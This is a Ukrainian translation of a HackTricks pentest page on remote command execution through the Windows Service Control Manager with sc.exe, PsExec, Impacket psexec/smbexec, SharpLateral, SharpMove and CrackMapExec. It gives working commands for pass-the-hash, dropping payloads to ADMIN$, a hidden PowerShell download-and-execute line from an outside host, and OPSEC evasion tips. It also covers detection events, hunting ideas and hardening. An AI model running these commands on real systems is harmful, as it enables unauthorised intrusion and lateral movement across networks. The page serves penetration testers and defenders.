# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Віддалене виконання служб (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Як це працює

Ці методи зловживають диспетчером керування службами Windows (SCM) через SMB/RPC, щоб віддалено виконувати команди на цільовому хості. Протокол віддаленого керування службами (SCMR) — це інтерфейс на основі RPC для налаштування та керування службами Windows на віддаленому комп’ютері. Маючи достатні дозволи, оператор може створити або переналаштувати службу, у шляху до виконуваного файла якої вказано команду, а потім запустити її для віддаленого виконання.<sup>[[5]](#references)</sup> Типова послідовність дій:

1. Автентифікуватися на цільовому хості через SMB/RPC (TCP/445); отримати доступ до спільного ресурсу ADMIN$, якщо для обраного варіанта потрібно розмістити там файл або отримати звідти результат.
2. Скопіювати виконуваний файл або вказати командний рядок LOLBAS, який має виконати служба.
3. Віддалено створити службу через SCM (MS-SCMR через \PIPE\svcctl), указавши цю команду або виконуваний файл.
4. Запустити службу для виконання корисного навантаження та за потреби перехопити stdin/stdout через іменований канал.
5. Зупинити службу й очистити систему (видалити службу та всі розміщені виконувані файли).

Requirements/prereqs:
- Локальний адміністратор на цільовому хості (SeCreateServicePrivilege) або явні права на створення служб на цільовому хості.
- Має бути доступний SMB (445), а брандмауер хоста має дозволяти віддалене керування службами; для варіантів, у яких його використовують для розміщення файла чи отримання результату, має бути доступний ADMIN$.
- Віддалені обмеження UAC: для локальних облікових записів фільтрація маркерів може блокувати мережевий доступ адміністратора, якщо не використовується вбудований обліковий запис Administrator або LocalAccountTokenFilterPolicy=1.
- Kerberos чи NTLM: використання імені хоста/FQDN дає змогу застосувати Kerberos; під час підключення за IP-адресою часто використовується NTLM (який може бути заблокований у середовищах із посиленим захистом).

Якщо обліковий запис служби не вказано, `CreateService` використовує `LocalSystem`, що має широкі локальні привілеї. Це пояснює значний вплив успішного виконання через SCM. Воно саме по собі не вимикає UAC або Microsoft Defender: виклику все одно потрібні права віддаленого доступу до SCM, а засоби контролю кінцевих пристроїв можуть перевірити або заблокувати службу чи корисне навантаження.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>Ручне виконання через ScExec/WinExec за допомогою sc.exe

Нижче показано мінімальний спосіб створення служби. Як виконуваний файл служби можна вказати скопійований EXE або LOLBAS на кшталт cmd.exe чи powershell.exe.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Під час запуску EXE-файла, який не є службою, очікуйте помилку тайм-ауту; виконання все одно відбудеться.
- Щоб зменшити помітність для OPSEC, віддавайте перевагу безфайловим командам (cmd /c, powershell -enc) або видаляйте залишені артефакти.

Докладніші інструкції: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Інструменти та приклади

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe із пакета Sysinternals

- Класичний інструмент адміністрування, який використовує SMB, щоб скопіювати PSEXESVC.exe до ADMIN$, встановлює тимчасову службу (типова назва — PSEXESVC) і проксіює введення-виведення через іменовані канали.
- Приклади використання:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Можна запускати безпосередньо із Sysinternals Live через WebDAV:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

ОПЕРАЦІЙНА БЕЗПЕКА
- Залишає події встановлення/видалення служби (часто назва служби — PSEXESVC, якщо не використано -r) і створює C:\Windows\PSEXESVC.exe під час виконання.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (аналог PsExec)

- Використовує вбудовану службу на кшталт RemCom. Копіює тимчасовий двійковий файл служби (зазвичай із випадковою назвою) через ADMIN$, створює службу (типова назва часто RemComSvc) і проксіює введення-виведення через іменований канал.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

У Kali приклади Impacket можуть бути розташовані в `/usr/share/doc/python3-impacket/examples/`. Якщо пароль не вказано, інструмент запитує його. Параметр `-k` в Impacket вказує використовувати автентифікацію Kerberos замість NTLM, зазвичай — із поточним кешем облікових даних або наданими обліковими даними.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Артефакти
- Тимчасовий EXE-файл у C:\Windows\ (8 випадкових символів). Типова назва служби — RemComSvc, якщо її не перевизначено.

### Impacket smbexec.py (SMBExec)

- Створює тимчасову службу, яка запускає cmd.exe і використовує іменований канал для введення-виведення. Зазвичай не копіює повний EXE-файл із корисним навантаженням; виконання команд є напівінтерактивним.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral і SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) реалізує кілька методів горизонтального переміщення, зокрема виконання команд через службу.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) підтримує автентифіковане віддалене виконання через SCM та кілька інших механізмів Windows, зокрема зміну/створення служб.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Також можна використовувати CrackMapExec для виконання команд через різні механізми (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec за допомогою SharpMove

Дія SCM створює службу з назвою `WindowsDebug` і вказує на корисне навантаження, яке вже є на віддаленому вузлі.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, виявлення та артефакти

Типові артефакти на вузлі/в мережі під час використання методів на кшталт PsExec:
- У журналі Security на цільовому вузлі з’являються події 4624 (тип входу 3) і 4672 (спеціальні привілеї) для використаного облікового запису адміністратора.
- Події Security 5140/5145 (File Share та File Share Detailed) свідчать про доступ до ADMIN$ і створення/запис файлів двійкових файлів служб (наприклад, PSEXESVC.exe або .exe із випадковою назвою з 8 символів).
- У журналі **System** подія 7045 від Service Control Manager засвідчує встановлення служби на цільовому вузлі: назви на кшталт PSEXESVC, RemComSvc або власні (`-r` / `-service-name`). Це доводить, що службу було встановлено, а не те, що її виконуваний файл запускався. Співвіднесіть його часову позначку та шлях до образу з подіями процесу або, якщо доступно, відповідним записом попереднього завантаження образу служби.<sup>[[4]](#references)</sup>
- Sysmon 1 (створення процесу) для services.exe або образу служби, 3 (мережеве підключення), 11 (створення файлу) у C:\Windows\, 17/18 (створення/підключення до каналу) для каналів на кшталт \\.\pipe\psexesvc, \\.\pipe\remcom_* або їхніх рандомізованих аналогів.
- Артефакт реєстру для ліцензійної угоди Sysinternals: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 на хості оператора (якщо не приховано).

Ідеї для пошуку загроз
- Створюйте сповіщення про встановлення служб, у яких ImagePath містить cmd.exe /c, powershell.exe або розташування TEMP.
- Шукайте створення процесів, у яких ParentImage — C:\Windows\PSEXESVC.exe, або дочірні процеси services.exe, що запускаються від імені LOCAL SYSTEM і виконують оболонки.
- Позначайте іменовані канали, що закінчуються на -stdin/-stdout/-stderr, або мають відомі назви каналів клонів PsExec.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Усунення типових несправностей
- Відмовлено в доступі (5) під час створення служб: обліковий запис насправді не має прав локального адміністратора, для локальних облікових записів діють обмеження віддаленого UAC або EDR перешкоджає доступу до шляху до двійкового файлу служби.
- `The network path was not found (53)` або не вдалося підключитися до ADMIN$: брандмауер блокує SMB/RPC або адміністративні спільні ресурси вимкнено.
- Kerberos не працює, але NTLM заблоковано: підключайтеся за іменем хоста/FQDN (а не IP-адресою), перевірте правильність SPN або передайте -k/-no-pass із квитками під час використання Impacket.
- Час очікування запуску служби вичерпано, але корисне навантаження виконалося: це очікувано, якщо файл не є справжнім двійковим файлом служби; записуйте вивід у файл або використовуйте smbexec для потокового введення-виведення.

## <span class="translation-source-anchor" id="hardening-notes"></span>Рекомендації з посилення безпеки
- У Windows 11 24H2 і Windows Server 2025 за замовчуванням потрібен SMB-підпис для вихідних підключень (а у Windows 11 — і для вхідних). Це не заважає легітимному використанню PsExec із дійсними обліковими даними, але запобігає зловживанню ретрансляцією непідписаного SMB і може впливати на пристрої, що не підтримують підписування.<sup>[[2]](#references)</sup>
- Нове блокування NTLM у клієнті SMB (Windows 11 24H2/Server 2025) може завадити переходу на NTLM під час підключення за IP-адресою або до серверів без підтримки Kerberos. У посилено захищених середовищах це порушить роботу PsExec/SMBExec, що використовують NTLM; використовуйте Kerberos (ім’я хоста/FQDN) або налаштуйте винятки, якщо це справді необхідно.<sup>[[2]](#references)</sup>
- Принцип мінімальних привілеїв: обмежуйте членство в групі локальних адміністраторів, надавайте адміністративні права Just-in-Time/Just-Enough, застосовуйте LAPS і відстежуйте/створюйте сповіщення про встановлення служб 7045.

## <span class="translation-source-anchor" id="see-also"></span>Див. також

- Віддалене виконання на основі WMI (часто з меншим використанням файлів):

{{#ref}}
./wmiexec.md
{{#endref}}

- Віддалене виконання на основі WinRM:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [PsExec — Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [Посилення безпеки SMB у Windows Server 2025 і Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Як за допомогою облікових даних отримати контроль над комп’ютерами Windows — частина 2 (PSExec і служби)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft — Усунення несподіваних перезавантажень за допомогою журналів системних подій](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Специфікації Microsoft Open Specifications — огляд протоколу віддаленого диспетчера керування службами](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub — SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn — обліковий запис LocalSystem](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn — функція `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
